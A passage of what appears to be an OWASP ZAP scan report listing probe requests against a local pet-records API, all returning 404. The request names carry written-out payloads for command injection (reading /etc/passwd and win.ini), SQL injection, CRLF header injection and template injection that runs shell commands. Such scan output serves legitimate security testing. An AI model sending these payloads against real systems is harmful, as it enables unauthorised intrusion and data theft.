  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any?\nSet-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any?\r\nSet-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any?\r\nSet-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any\nSet-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any\r\nSet-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any\r\nSet-cookie: Tamper=36d25e8f-19ed-4c24-97d0-437fc5f425b1\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("response.write(705,196*920,305)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj 7447*4499 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj#set($x=9566*1717)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj#{2902*1911}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj${1233*4643}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj<%=1670*8712%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj<p th:text=\"${9073*2043}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{#7440*9312}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{3194*5867}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{@7943*3224}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{@math key=\"2449\" method=\"multiply\" operand=\"5895\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{13000|add:85840}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{7879*8637}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{=3823*6013}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{print \"3825\" \"1568\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
